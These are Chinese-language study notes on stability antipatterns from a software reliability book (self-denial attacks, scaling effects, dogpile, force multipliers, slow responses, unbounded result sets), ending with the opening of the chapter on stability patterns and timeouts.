> 例子：**ATG（Oracle Commerce）基础设施**中，**一个 lock manager** 统一处理**分布式锁管理**以保证缓存一致性。任何服务器要更新一个启用了分布式缓存的 `RepositoryItem`，都必须：**获取锁 → 更新 item → 释放锁 → 广播该 item 的缓存失效**。
> - **这个 lock manager 是一个单一资源（singular resource）。随着站点水平扩展，它先是成为瓶颈，最后成为风险。**
> - **若某个热门商品被无意修改（例如编程错误），你会看到：数百台服务器上的数千个请求处理线程，全部串行化地等待对同一个 item 的写锁。**

> [!tip] 规避手段
> | 手段 | 说明 |
> |---|---|
> | **Shared-nothing 架构** | 每台服务器**不需要知道任何其他服务器**即可运行；不共享数据库、集群管理器或任何其他资源。这是**水平扩展的假想理想态** —— 现实中总有一定程度的争用与协调，但我们可以**逼近**它 |
> | **解耦中间件（decoupling middleware）** | 在不共享的情况下降低过量需求的影响 |
> | **让共享资源本身水平可扩展** | 通过冗余 + **backside synchronization protocol** |
> | **设计 fallback 模式** | 例如：提供**悲观锁**的 lock manager 不可用时，**应用退化为使用乐观锁** |
> | **预留专用容量** | 若用硬件负载均衡做流量管理，可以**划出一部分基础设施或临时申请云资源**专门承接这次促销/流量洪峰。前提是**异常流量被引导到系统的一部分** —— 即使这块专用部分熔掉，**至少系统其余部分的常规行为仍然可用** |
> | **Autoscaling** | 能帮上忙，但**注意滞后时间：拉起新虚拟机需要宝贵的几分钟。建议“pre-autoscale” —— 在营销活动发出之前先抬高配置。** |
> | **对人的部分** | **培训、教育、沟通** —— 至少保持沟通渠道畅通，你才有机会保护系统，甚至帮他们达成目标而不危及系统 |

> [!note] Remember This（三条）
> 1. **Keep the lines of communication open.** —— 自我拒绝攻击源自组织内部。**确保没有人发送带深层链接的群发邮件。分批群发（in waves）以摊平峰值负载。为这些优惠的首次点击创建静态“landing zone”页面。当心 URL 里嵌入的 session ID。**
> 2. **Protect shared resources.** —— **当心 Fight Club bugs：前端负载增加导致后端处理量指数级增长。**
> 3. **Expect rapid redistribution of any cool or valuable offer.** —— **这世上没有所谓的“限量分发”。** 即使你限制了这个超值优惠的可兑换次数，**你依然会被那些抱着希望想弄一台 $99 的 PlayStation Twelve 的人挤爆。**

---

#### 4.7 Scaling Effects（p71）

> [!abstract] 生物学类比：平方-立方定律（square-cube law）
> 为什么永远看不到**大象那么大的蜘蛛**？
> $$\text{体重} \propto \text{体积} = O(n^3), \quad \text{腿部力量} \propto \text{横截面积} = O(n^2)$$
> 把小动物放大十倍，则**强度/重量比变成小版本的十分之一**，腿就撑不住了。
> **对应到软件：任何时候存在 “many-to-one” 或 “many-to-few” 关系，一侧增长时你就会挨 Scaling Effects 的打。**
> > “**十台机器调用时毫发无伤的数据库服务器，在你再加五十台之后可能惨烈地崩溃。**”

> [!warning] 为什么测不出来
> **开发环境中每个应用跑在一台机器上；QA 里几乎每个应用看起来是一到两台机器；到了生产却有极小、中等、大、巨大的各种尺寸。** 因为开发/测试环境**很少复制生产规模**，Scaling Effects 很难被提前看到。

##### 4.7.1 Point-to-Point Communications（p72）

> [!info] 建议复习原书图表：第 72 页 - 图 4-7 / 4-8（开发环境、QA、生产中的点对点）
> 一句话概括：Dev Server（App 1）→ QA（QA Server 1 App 1 ↔ QA Server 2 App 2）→ Prod（Prod Server 1..n 每个 App 1..n 互通）。
> **核心结论：连接总数随实例数的平方增长。放大到一百个实例，$O(n^2)$ 会变得相当痛苦。**

> [!note] 一个重要区分（易被误读）
> **要区分“服务内部的点对点”和“服务之间的点对点”。**
> 服务之间的通常模式是：**从我的机器群 fan-in 到你机器前面的负载均衡器** —— 这是另一种情形，这里说的不是“每个服务调用每个服务”。

> [!warning] 关键结论
> 除非你是 Microsoft 或 Google，否则不太可能搭得起和生产同规模的测试集群 ——
> **“This type of defect cannot be tested out; it must be designed out.”**
> （这类缺陷**测不出来，只能设计掉**。）
>
> **没有“最好”的选择，只有针对特定情况的好选择**：如果应用永远只有两台服务器，**点对点通信完全没问题 —— 只要通信写得在另一台服务器死掉时不会阻塞就行！**

| 随服务器数量增长的替代方案 | 评价 |
|---|---|
| **UDP broadcasts** | 能干活但**带宽不高效**；且**给不关心该消息的服务器带来额外负载**（NIC 收到广播后必须通知 TCP/IP 栈） |
| **TCP / UDP multicast** | 更高效 —— **只有感兴趣的服务器才会收到消息** |
| **Publish/subscribe messaging** | 更好 —— **即使某台服务器在消息发出的那一刻没在监听，它也能事后取到**。但往往会带来**相当可观的基础设施成本** |
| **Message queues** | 同上，按规模选型 |

> **此时正是应用 XP 原则 “Do the simplest thing that will work” 的好时机。**

##### 4.7.2 Shared Resources（p73）

> [!info] 建议复习原书图表：第 74 页 - 图 4-9（App 1..6 → Common Service）
> 一句话概括：水平扩展层里所有成员都要用的某个设施（某些应用服务器里是 **cluster manager 或 lock manager**）。
> **核心结论：它被压垮时会成为限制容量的瓶颈；尤其在它被“排他性”使用时，争用概率随该层事务数和客户端数一起放大。**

| 情形 | 结果 |
|---|---|
| 共享资源是**冗余且非排他**的（能同时服务多个消费者） | 没问题；饱和了就**再加一倍**，把瓶颈一起扩展掉 |
| **最可扩展的架构 —— shared-nothing** | 每台服务器独立运行、不需要协调、不需要调用任何集中式服务；**容量基本随服务器数量线性扩展** |
| ⚠️ **shared-nothing 的代价可能是 failover** | **会话 failover 的例子**：用户 session 在应用服务器 A 的内存里；A 挂了，下一次请求被导向 B；希望这段过渡对用户无感 → 就要把 session 加载到 B → **这就必然需要某种协调**（每次页面请求后把 session 发给备份服务器 / 序列化进数据库表 / 与另一台指定服务器互共享 session）。**多数 session failover 策略都意味着某种程度的共享资源** |
| **逼近 shared-nothing 的办法：降低共享资源的 fan-in** | 例如 session failover 里：**把应用服务器两两配对，互为对方的 failover 服务器** |

> [!warning] 排他性使用的共享资源 —— 最危险的一类
> **争用概率随「该层处理的事务数」和「该层的客户端数」一起放大。**
> 饱和 → **连接积压（connection backlog）**；积压超过 **listen queue** → **事务失败**。
> > **“At that point, nearly anything can happen.”** —— 之后会怎样取决于调用方需要这个共享资源提供什么功能。**特别是 cache manager（为分布式缓存提供一致性）的情形，事务失败会导致脏数据 —— 或者更糟，数据完整性丢失。**

> [!tip] Remember This（三条）
> 1. **Examine production versus QA environments to spot Scaling Effects.** —— 从小的一对一开发/测试环境迁到全尺寸生产环境时挨打。
> 2. **Watch out for point-to-point communication.** —— 连接数随参与者数量的平方上升；一旦涉及**几十台服务器**，就可能需要换成某种一对多通信。
> 3. **Watch out for shared resources.** —— 共享资源可以是瓶颈、容量约束与稳定性威胁。**对它做重度压力测试；并确保当它变慢或锁死时，它的客户端仍能继续工作。**

---

#### 4.8 Unbalanced Capacities（p75）

> [!abstract] 一句话
> **无论资源供给需要几个月、几周还是几秒，层与层之间都可能出现比例失配** —— 使得某一层/服务**用超出对方容量的请求把对方淹没**。
> ⚠️ **尤其当你调用的是有速率限制/被 throttle 的 API！**

> [!info] 建议复习原书图表：第 76 页 - 图 4-10（前端 vs 后端容量）
> 一句话概括：**Front End = 20 Hosts / 75 Instances / 3,000 Threads**；**Back End = 6 Hosts / 6 Instances / 450 Threads**。
> **核心结论：前端永远有能力淹没后端，因为两者的容量并不平衡。**

> [!note] 为什么「按预测配够」不够
> 服务结算页的那点线程里，只有**极小一部分**会去查 “排班服务”（看能否安排本地配送队上门安装）。你可以用数学和统计来预测同时并发调用排班系统的线程数 —— 数学不难，但它同时依赖统计与假设，**而这一组合是出了名的容易被操纵**。只要排班服务能处理得住这个预测就可以……**并非必然。**
> **假设营销搞了一次自我拒绝攻击 —— 限时一天免费安装任意大件家电**：突然间，涉及排班查询的前端线程占比可能是原来的 **2 倍、4 倍甚至 10 倍**。

> [!warning] 为什么不干脆每一层都按最大容量建
> **为了在某天流量全涌向某个服务这种万一的机会，把所有服务都建成同等规模，是资本的严重误用** —— 基础设施会有 **99% 的时间闲置，只为了五年里那一天！**
> 因此**调用方与服务提供方都必须为请求海啸做好准备**：
> | 角色 | 手段 |
> |---|---|
> | **调用方（caller）** | **断路器 Circuit Breaker** —— 当响应变慢或连接被拒绝时，缓解下游服务的压力 |
> | **提供方（provider）** | **握手 Handshaking** 与 **背压 Backpressure** —— 通知调用方收着点（throttle back） |
> | **提供方（保护关键调用者）** | **舱壁 Bulkheads** —— 为关键服务的高优先级调用方**预留容量** |

##### 4.8.1 Drive Out Through Testing（p77）

> [!note] 为什么 QA 里观察不到失衡容量
> **QA 里每个系统通常被缩水到只有两台服务器** → 集成测试时前端两台、后端两台，**比 1:1**。而生产里（预算花得多的地方）**这个比例可能是 10:1 甚至更糟**。
> **要不要让 QA 成为整个企业的精确等比副本？想得很美，但你做不到。**
> → 可行替代：**使用测试装置（Test Harnesses, p113）** —— 让 harness **模拟后端系统在负载下枯萎（wilting under load）**，来**验证前端系统是否优雅降级**（另见 Handle Others' Versions, p270）。

> [!tip] 作为服务提供方该怎么办（三板斧）
> 1. **容量建模（capacity modeling）**，先确保“在同一个球场里”。
> > “ **Three thousand threads calling into seventy-five threads is not in the ballpark.** ”
> > ⚠️ **原文前后不一致（显式标注）**：第 76 页的图中后端是 **6 instances / 450 threads**，但第 77 页正文写的是 “calling into **seventy-five** threads”。两处数量不一致（450 vs 75），**正文此处可能是沿用了另一版本/笔误**；复习时以图为准理解“数量级失配”，不要拘泥具体数字。
> 2. **不要只用常规负载测试。** 取前端**可能发出的最大调用数，翻倍，全部打向你最昂贵的事务**。有韧性的系统可能会变慢 —— **甚至因为无法在允许时间内完成而开始 fail fast**（Fail Fast, p106）—— 但**负载下降后应该恢复**。**崩溃、挂死线程、空响应或胡言乱语的回复，说明你的系统活不下来，而且很可能就此启动一次级联失效。**
> 3. **如果可以用 autoscaling 应对激增的需求 —— 它不是灵丹妙药**：它存在**滞后**，而且**可能只是把问题沿着链路传给一个已经过载的平台服务**。此外，**务必对你的 autoscaling 施加某种财务约束，作为风险管理措施。**

> [!note] Remember This（四条）
> 1. **Examine server and thread counts.** —— 检查生产与 QA 中前端/后端服务器比例，以及**双方各自能处理多少线程**。
> 2. **Observe near Scaling Effects and users.** —— 失衡容量是 Scaling Effects 的一个特例：关系的一侧比另一侧扩展得多得多。**一次流量模式变化（季节性、市场驱动、舆论驱动）会让一向温和的前端突然淹没后端**，正如一个 Reddit 热帖或名人推文导致流量突然涌向网站那样。
> 3. **Virtualize QA and scale it up.** —— 即便生产环境尺寸固定，**也别让 QA 困在可怜的两台服务器上。把它放大。** 试着把 caller 与 provider 缩放到不同比例做测试；**这一切都可以通过你们的数据中心自动化工具来完成。**
> 4. **Stress both sides of the interface.** —— 做后端：看看它在**突然承受十倍历史峰值、且打在最贵事务上**时会怎样（是彻底失败？还是变慢后恢复？）。做前端：看看**调用后端时对方不响应或极慢**会怎样。

---

#### 4.9 Dogpile（p78）

> [!abstract] 电力恢复的类比
> 大规模停电很像软件故障：始于一个小事件（一根电线在树上接地），在高压力条件下变成影响数百万人的级联故障。
> **过去的常见情况：电力恢复后几秒钟内又断了** —— 数百万台空调和冰箱同时启动产生的**电流需求浪涌**超过了刚恢复的供给。**在大都市的热浪中尤其常见。** 增加的电流负载恰好打在供给最低的时刻 → **超额需求把断路器又顶开了。灯又灭了。**
> （现在更智能的电器与更现代的控制系统缓解了这一种失效模式，但仍有两条有用教训。）

| 教训 | 内容 |
|---|---|
| ① **只有“完整组装起来的系统”才会表现出这种行为** | 需要 motors + transmission lines + circuit breakers + generators + control systems 全部就位，**任何更小的组件子集都无法产生同样的结果** —— “ **Troubling when you think about QA environments, isn’t it?** ” |
| ② **稳态负载可能与启动/周期性负载显著不同** | 想象一个应用服务器集群启动：**每一台都要连数据库并加载一些引用/种子数据，每一台都从冷缓存开始、只能逐渐达到有用的工作集。在此之前，大多数 HTTP 请求都会翻译成一次或多次数据库查询** → **应用启动时的数据库瞬时负载远高于运行一段时间之后** |

> [!tip] Colo Workaround 边栏 —— Craig Andera（Adzerk 开发者）
> “我曾在一家房地产公司的 IT 部门，和维护服务器的同事一个组，常进出机房帮忙做维护。机房设备越来越多，有一天**跳闸了**。**复位时所有计算机一起启动，猛拉电流 —— 又跳了。** 两种修法：
> 1. **让机器一台一台起来。**
> 2. **把螺丝刀插进断路器手柄里，让它没法再跳。**
>
> 第 2 种方法的后续：**必须再夹一个风扇给受力过载的断路器吹风降温。**”

> [!note] 术语：**dogpile** —— 来自美式橄榄球，指持球者被压在一大堆类固醇肉体的金字塔底部。
> **当一堆服务器同时施加这种瞬时负载时，就叫 dogpile。** 发生场景：
> - 启动若干台服务器（例如一次代码升级后重启）
> - **cron job 在午夜触发（或任何一个整点触发）**
> - **配置管理系统推送了一次变更** —— 某些配置管理工具允许你配置一个**随机化的 “slew（偏移）”**，使各服务器在略微不同的时间点拉取变更，**把 dogpile 摊散到几秒内**

> [!warning] 另一类：外部现象导致的同步“脉冲”
> 想象城市街道每个路口都有人行红绿灯：**允许通行时人们会成团移动**；步行速度不同会让他们有一定程度的离散，但**下一个红绿灯又把他们重新同步成一团**。
> → **留意任何「许多线程阻塞等待某一个线程完成」的地方。当这个 logjam 被解开时，刚刚被解放的那些线程会一起 dogpile 任何下游系统。**
> - **脉冲也可能在负载测试中形成**：如果虚拟用户脚本里有**固定时长等待**。做法是：**脚本里每一次 pause 都应该施加一个小的随机 delta。**

> [!note] Remember This（三条）
> 1. **Dogpiles force you to spend too much to handle peak demand.** —— 它集中了需求，需要的峰值容量**高于把浪涌摊开时所需**。
> 2. **Use random clock slew to diffuse the demand.** —— **别把所有 cron job 都设在午夜或任何整点。打散它们。**
> 3. **Use increasing backoff times to avoid pulsing.** —— **固定的重试间隔会把调用方的需求集中在那一个周期上**；改用 backoff 算法，让不同调用方处在**各自不同的退避阶段**。

---

#### 4.10 Force Multiplier（p80）

> [!abstract] 一句话
> **像杠杆一样，自动化让管理员以更小的力气做出更大的动作 —— 它是力量倍增器（force multiplier）。**
> 因此它也**放大事故**。

##### 4.10.1 Outage Amplification（p80）

> [!note] 真实案例：**2016 年 8 月 11 日 Reddit 宕机**（不可用约 **90 分钟**，降级服务再约 **90 分钟**）
> 按 Reddit 管理员自己的 postmortem，事故源于**人为的手动变更与自动化平台之间的冲突**：
> 1. 管理员为了升级一个 **ZooKeeper 集群**，**先关掉了他们的 autoscaler 服务**；
> 2. 升级过程中，**包管理系统检测到 autoscaler 处于关闭状态，就把它重启了**；
> 3. **autoscaler 重新上线，读到了部分迁移中的 ZooKeeper 数据** —— 这份不完整的数据反映的是一个**比当前实际运行小得多的环境**；
> 4. **autoscaler 判定服务器开得太多了，于是关掉了大量应用与缓存服务器 —— 宕机开始；**
> 5. 过了一段时间，管理员识别出 autoscaler 是元凶，**覆盖它并手工恢复实例**。实例起来了，但**缓存是空的** → **它们同时向数据库发请求 → 形成了针对数据库的 dogpile**。此时 Reddit 虽已上线但**慢得没法用**；
> 6. 最终缓存热起来足以应对常规流量，长夜结束 —— “**用户恢复了对一切持不同意见者投反对票的活动。换言之，正常活动恢复了。**”

> [!warning] 这次事故最有意思的地方
> **它产生于“自动化平台对系统应有状态的 belief”与“管理员对系统应有状态的 belief”之间的冲突：**
> - 包管理系统**不知道** autoscaler 本应处于关闭状态；
> - autoscaler 也**不知道**它的真相来源（ZooKeeper）**暂时说不出真相**。
> > “ **Like HAL 9000, the automation systems were stuck between two conflicting sets of instructions.** ”（像《2001 太空漫游》的 HAL 9000 一样。）

> [!info] 建议复习原书图表：第 81–82 页 - 图 4-11 / 4-12（服务发现正常 vs 节点被网络分区）
> 一句话概括：正常时 Discovery Service 的三个节点互相 gossip 同步注册信息、对服务做健康检查，对外汇报 “all services OK”；**当 node 3 自己被网络分区时，它把所有健康检查都判为失败，并通过 gossip 把“一切都崩了”的信念传播给整个集群**。
> **核心结论：服务发现系统本身也是分布式系统，它可能把自己的局部视野误当成全局真相，从而在瞬间把故障放大到全系统。**

> [!note] 服务发现系统的两条说明
> - **服务发现服务本身是一个试图向其他分布式系统汇报许多分布式系统状态的分布式系统。** 它的节点互相 **gossip** 同步知识、周期性跑**健康检查**；**若某个服务的单个实例不再响应，发现服务就移除该节点的 IP** —— **难怪它们能放大故障。**
> - **最棘手的失效模式：某个服务发现节点自身被从网络其余部分分区出去。** 如图，**node 3 再也无法触达任何被管理服务**。
> > “ Node 3 kind of panics. **It can’t tell the difference between ‘the rest of the universe just disappeared’ and ‘I’ve got a blindfold on.’** ”
> > 但如果 node 3 **还能与 node 1、2 gossip**，它就能把自己的信念传播给整个集群。**忽然之间服务发现汇报：可用的服务为零。** 任何需要某个服务的应用都被告诉：“对不起，看起来数据中心被陨石砸了。它是个冒烟的弹坑。”
>
> **类似地**：一个负责启停机器实例的**平台管理服务**若形成的信念是“一切都挂了”，它就会**启动运行这家企业所需的每一个服务的一份新副本**。

> [!note] 术语：**Control Plane（控制平面）**
> **指那些为了帮助管理基础设施与应用而存在的软件，而不是直接交付用户功能的软件。**
> **Logging、Monitoring、Schedulers、Scalers、Load balancers、Configuration management —— 全都是控制平面的一部分。**
>
> **共同主线**：自动化**不再是简单地执行人类管理员的意志**，而更像是**工业机器人**：**控制平面感知系统当前状态 → 与期望状态做比较 → 施加变更使当前状态趋向期望状态。**
> - Reddit 事故：**ZooKeeper 保存了期望状态的表示，而这个表示（暂时地）是错的。**
> - 服务发现：被分区的节点**无法正确感知当前状态**。
> - 另一类：期望状态**被算错且不可能/不切实际** —— 例如一个天真的 scheduler（naive scheduler） 为了在固定时间内排空队列，算出的实例数可能是 **“infinity”**。
> > “ **That will smart when the Amazon Web Services bill arrives!** ”（AWS 账单到手时会很痛。）

##### 4.10.2 Controls and Safeguards（p83）

> [!tip] 借鉴 OSHA 的机器人安全建议
> 美国有个机构叫 **OSHA（Occupational Safety and Health Administration）**。我们在软件领域不常见他们，**但可以从他们给机器人的安全建议里学习**。工业机器人有**多层 safeguard** 防止对人、机器、设施造成伤害，**特别是用限制器件与传感器检测机器人何时不在“正常”工况下运行**：
> - 一个旋转关节的旋转范围会**基于预期运行包络（operating envelope）被限制**，且**远小于该臂实际能到达的全范围**；
> - **旋转速率会被限制** —— 万一夹持失败，不至于把车门甩得满装配车间飞；
> - 有些关节甚至检测**是否没有对抗预期的重量/阻力**（比如“前面掉下来了”的情形）。

> [!note] 对应到控制平面软件的 5 条 safeguard
> 1. **如果观测结果报告超过 80% 的系统不可用，那更可能是观测器本身出了问题，而不是系统。**（$>80\%$ 阈值）
> 2. **施加迟滞（hysteresis）**（见 Governor, p123）。**快速启动机器，但慢速关闭机器。启动新机器比关掉旧机器更安全。**
> 3. **当期望状态与观测状态之间的差距很大时，发出信号请求确认。** —— 这相当于工业机器人上那盏**黄色的大旋转警示灯**。
> 4. **消耗资源的系统应该有足够的状态去检测自己是否在试图拉起「无穷多」实例。**
> 5. **内置减速区以应对动量（momentum）。** —— 假设控制平面每秒感知到超额负载，而拉起一台虚拟机要 **5 分钟**：**它必须确保不会因为高负载持续存在而启动 300 台虚拟机。**

> [!note] Remember This（三条）
> 1. **Ask for help before causing havoc.** —— 基础设施管理工具能在极短时间内造成极大影响。**在其中内置限制器与 safeguard，以免它们一次性毁掉你的整个系统。**
> 2. **Beware of lag time and momentum.** —— 自动化发起的动作需要时间，而**这个时间通常长于一个监控间隔**，因此必须为系统对该动作的响应留出延迟的余地。
> 3. **Beware of illusions and superstitions.** —— **控制系统会感知环境，但也可能被骗。** 它们计算一个期望状态和一个关于当前状态的“信念” —— **两者任一个都可能出错。**

---

#### 4.11 Slow Responses（p84）

> [!abstract] 一句话
> **产生一个慢响应比拒绝连接或返回错误更糟** —— 尤其对中间层服务而言。
> - **快速失败**让调用系统能**迅速结束**这次事务的处理（成功或失败取决于应用逻辑）；
> - **慢响应**则同时占用**调用方和被调方**的资源。

| 成因 | 机制 |
|---|---|
| **过量需求**（最常见） | 所有可用请求处理器都在忙，**没有余量**接受新请求 |
| **内存泄漏** | 泄漏往往以慢响应的形式表现 —— **VM 越来越吃力地回收足够空间来处理事务。表现为 CPU 利用率很高，但那全是 GC 造成的，不是事务本身的工作量** |
| **网络拥塞** | 作者在 LAN 内少见，**跨 WAN 绝对可能**，尤其当协议太 chatty（话痨）时 |
| **自制 socket 协议的 TCP stall** | 更常见的其实是：**应用的 socket 发送缓冲区被抽干、接收缓冲区被填满，造成 TCP 停顿**。这通常发生在**手写的底层 socket 协议中 —— 其 `read()` 例程没有循环读直到接收缓冲区被排空** |

> [!warning] 传播方式
> **慢响应倾向于逐层向上传播，形成「渐进形式的级联失效」。**

> [!tip] 让自己能监测自己的性能（并在不满足 SLA 时拒绝服务）
> **具体参数示例**：假设你的服务被要求在 **100 毫秒**内响应；**当最近 20 笔交易的移动平均值超过 100 毫秒时**，系统可以**开始拒绝请求**：
> - **应用层**：在既定协议内返回错误响应；
> - **连接层**：直接拒绝新的 socket 连接。
> ⚠️ **任何这类拒绝服务的行为都必须有充分文档，并且是调用方预期得到的。**
> （作者玩笑：“既然那个系统的开发者一定读过这本书，他们早就为失效做好了准备，他们的系统会优雅地处理。”）

> [!note] Remember This（三条）
> 1. **Slow Responses trigger Cascading Failures.** —— 上游系统变慢，它们自己也随之变慢，并在响应时间超过自身超时时变得脆弱。
> 2. **For websites, Slow Responses cause more traffic.** —— **等待页面的用户会频繁点 Reload，给你已经过载的系统制造更多流量。**
> 3. **Consider Fail Fast.** —— 若系统为自己的响应性做了埋点，它就知道自己什么时候变慢了。**考虑在平均响应时间超过系统允许时间（或至少超过调用方超时！）时立即返回错误响应。**
> 4. **Hunt for memory leaks or resource contention.** —— **数据库连接供给不足引发的争用会产生慢响应；慢响应又加剧争用 → 自我强化循环。** 内存泄漏导致 GC 过度劳作 → 慢响应。低效的底层协议造成网络停顿 → 慢响应。

---

#### 4.12 Unbounded Result Sets（p86）

> [!abstract] 一句话
> **带着怀疑去设计，你就会获得韧性。问：“系统 X 能做出什么来伤害我？”**
> 大多数应用对自己的数据库服务器信任过头了。**常见的代码结构：向数据库发查询，然后遍历结果集、逐行处理（通常是把数据对象加进集合）。当数据库突然返回五百万行而不是平常的一百来行时会怎样？**
> **除非应用显式限制它愿意处理的结果数，否则它可能耗尽内存，或在用户早已失去兴趣之后还在 while 循环里空转。**

> [!warning] 真实案例：**Black Monday**
> 有一天，作者最喜欢的那个商务服务器 —— **毫无征兆地，农场里每一个实例（一百多台独立的、负载均衡的实例）都开始行为异常**。看起来几乎是随机的：
> | 时间线 | 现象 |
> |---|---|
> | T | 某个实例还好好的 |
> | T + 几分钟 | 它开始占用 **100% CPU** |
> | T + 再三四分钟 | 它**带着 HotSpot 内存错误崩溃** |
>
> - 运维团队重启得有多快就有多快，但**起来要几分钟用于启动和预热缓存**；**有时它们在还没启动完成前就开始崩**。
> - **我们无法让超过 25% 的容量保持在线。**
>
> **排查过程**：
> 1. 派系统管理员和网络工程师去找 DoS 攻击；DBA 报数据库**健康但负载很重**（因为启动时每个实例都要发**几百条查询**预热缓存）。
> 2. 有些实例**在接受请求之前就崩了** → 说明与入站请求无关。
> 3. 高 CPU 看起来像 GC → 去看内存问题。**看着一个实例的 “heap available” 一路走向零，到零后不久 JVM 就拿到 HotSpot 错误。**
> 4. **知识点**：**通常 JVM 内存耗尽只是抛 `OutOfMemoryError`。只有当它正在执行某段在调用 `malloc()` 后不检查 NULL 的 native 代码时才会崩溃。** 当时唯一已知的 native 代码是 **type 2 JDBC 驱动**（type 2 = 用一层薄 Java 去调用数据库厂商的 native API 库；调用 native 代码让 JVM 和任何 C 程序一样容易崩）。果然，dump 出来的栈显示执行深埋在数据库驱动里。
> 5. DBA 追踪查询 —— 全都平淡无奇，没有那种手写的 SQL 怪物（八路 union、每个子查询五个 join）。**最后那条只是打一张 message 表**，应用用它做**数据库版 JMS 实现**，主要用来互相通知何时刷缓存。**这张表本不该超过 1,000 行，但 DBA 发现它高居最昂贵查询榜首。**
> 6. **根因**：不知何故，那张通常很小的表里有 **超过一千万行**。因为应用服务器的写法就是 `select` 出表中所有行，**每个实例都会试图接收这一千万多条消息**：
>    - `select for update` → **给这些行上锁**；
>    - 把这些消息变成对象 → **用光可用内存 → 崩溃**；
>    - 崩溃后 **数据库回滚事务、释放锁**；
>    - **然后下一个应用服务器跳下悬崖，去查这张表。**
>
> > **“We did an extraordinary amount of hand-holding and manual work to compensate for the lack of a LIMIT clause on the app server’s query. By the time we had stabilized the system, Black Monday was done…it was Tuesday.”**
> > （后来他们确实查清了为什么那张表会有一千万条消息 —— “但那是另一个故事了。”）

> [!note] 抽象层面的理解
> **无限结果集发生在「调用方允许对方系统说了算」的时候。这是一种**握手**的失败。** 在任何 API 或协议里，**调用方永远应该表明它准备接受多少响应。**
> - **TCP 在 “window” 头字段里就是这么做的。**
> - **搜索引擎 API 允许调用方指定返回多少条结果、起始偏移是多少。**
> - ⚠️ **SQL 没有标准语法来限制结果集大小。**
> - ⚠️ **ORM：支持用查询参数限制一次查询返回的结果，但在「跟随关联」（如 container → contents）时通常不限制结果。** → **当心任何可能累积无限子对象的关系**，例如 **订单 → 订单行**、**用户 profile → 站点访问**；**保存变更审计轨迹的实体同样可疑。**

> [!warning] 另一个隐藏陷阱：分布形态会从 QA 变到生产
> 早期的社交媒体站点假设**每用户连接数服从类似钟形曲线的分布**。**实际上它是幂律分布（power law distribution），行为完全不同。**
> **如果你用钟形曲线分布的关系做测试，你永远想不到会加载到一个拥有比平均值多一百万倍关系的实体 —— 但在幂律分布下这是必然发生的。**
> ⚠️ 因此：**即便是一次“取客户的订单”这种遍历，在系统上线一年后也可能返回巨大的结果集 —— 而这等于给你最好、最忠诚的客户提供了最糟糕的性能！**

```sql
-- Microsoft SQL Server
SELECT TOP 15 colspec FROM tablespec

-- Oracle (since 8i)
SELECT colspec FROM tablespec
WHERE rownum <= 15

-- MySQL and PostgreSQL
SELECT colspec FROM tablespec
LIMIT 15
```

> [!note] 一个“不彻底但比没有好”的解法
> **查出全部结果，但在处理循环里达到最大行数后 break 出来。** 这确实给应用服务器带来了一点稳定性，**代价是浪费数据库容量**。
> **无限结果集是慢响应的常见成因，它们也可能源于违反了**稳态**（see Steady State, p101）。**

> [!tip] Remember This（三条）
> 1. **Use realistic data volumes.** —— **典型的开发与测试数据集太小，暴露不出这个问题。你需要生产规模的数据集**；附带好处：用生产规模数据做性能测试，你得到的信息也更可靠。
> 2. **Paginate at the front end.** —— **把分页细节内建进你的服务调用：请求应含「起始项」和「数量」参数；应答应（粗略地）指明结果总数。**
> 3. **Don’t rely on the data producers.** ——
> > **“The only sensible numbers are ‘zero,’ ‘one,’ and ‘lots,’ so unless your query selects exactly one row, it has the potential to return too many.”**
> > （唯一有意义的数字是“零”“一”和“很多” —— **除非你的查询只取一行，否则它就可能返回太多。**）
> 4. **Put limits into other application-level protocols.** —— **Service 调用、RMI、DCOM、XML-RPC 以及任何其他 request/reply 调用，都容易返回巨大的对象集合从而吃掉太多内存。**

---

#### 4.13 Wrapping Up（p90）

> [!note] 承上启下
> 本章覆盖了很大一片黑暗地带：审视了系统在**内部与外部**受到威胁的多种方式。**这些反模式几乎存在于每一个服务与应用中。**
> **好消息！是时候走出这片幽暗之谷进入光明了 —— 是时候讨论那些能保护你软件的**稳定性模式**了。**

---

## Part I 总结 & 第 5 章导言

### 第 5 章 Stability Patterns（p91）

> [!abstract] 本章主线
> “We have traveled through the vale of shadows. Now it is time to come in to the light.” —— 上一章看完要避免的反模式，本章看它们的**反面**：一些能**减少、消除或缓解**裂纹影响的模式。
> **这些模式没有一个能帮你的软件通过 QA**，但它们能让你睡个整觉，或者至少吃一顿不被打断的家庭晚餐。

> [!warning] 开场两句必须记住的价值观
> 1. **不要以为包含这些模式越多的系统就越优越。“应用的模式数量（count of patterns applied）”从来都不是一个好的质量指标。**
> 2. 相反，要培养一种 **recovery-oriented mind-set（面向恢复的思维方式）**。
> > “ At the risk of sounding like a broken record, I’ll say it again: **expect failures.** Apply these patterns wisely to **reduce the damage done by an individual failure**. ”
> > （冒着听起来像破唱片的风险再说一次：**预期失效。** 明智地应用这些模式，以减少**单次失效**造成的损害。）

> [!note] 反模式 → 模式 速查对照表（复习首选入口）
> | 反模式（Ch4） | 主要对策（Ch5） |
> |---|---|
> | Integration Points | **超时 Timeouts / **断路器** Circuit Breaker / Decoupling Middleware / **握手** Handshaking / Test Harnesses** |
> | Chain Reactions | **舱壁 Bulkheads**（拆分 pool）+ Autoscaling 健康检查；调用侧 **断路器** |
> | Cascading Failures | **断路器 + 超时**；**握手**/**背压** Backpressure（提供方侧） |
> | Users | 会话瘦身、**稳态 Steady State**、[[限流]] Shed Load / Governor |
> | Blocked Threads | **超时**、proven primitives、**future + 自有工作线程池** |
> | Self-Denial Attacks | **shared-nothing**、**握手**/**背压**、**静态 landing zone**、pre-autoscale |
> | Scaling Effects | 一对多通信替代点对点、**减少共享资源 fan-in** |
> | Unbalanced Capacities | 调用侧**断路器**；提供方**握手**+**背压**；**舱壁**为高优先级调用方保留容量 |
> | Dogpile | **随机 clock slew**、**递增退避** |
> | Force Multiplier | **Governor**（含迟滞、安全区响应曲线、80% 观测阈值） |
> | Slow Responses | **Fail Fast**、Shed Load、**稳态**（查内存泄漏） |
> | Unbounded Result Sets | 分页 + `LIMIT` / `TOP` / `rownum`；**稳态** |

---

#### 5.1 Timeouts（p91）

> [!abstract] 一句话
> **网络是会出错的（networks are fallible）。** 电线可能断、沿途交换机/路由器可能坏、你要寻址的计算机可能坏 —— **“你的恒温器没法跟你的电视说话，因为微波炉开着。”** 即使通信已建立，这些元素任一都可能在任意时刻失效。
> **你的代码不能永远等待一个可能永不到来的响应；迟早它必须放弃。Hope is not a design method.（希望不是一种设计方法。）**

> [!note] 作者的切身体会（origin story）
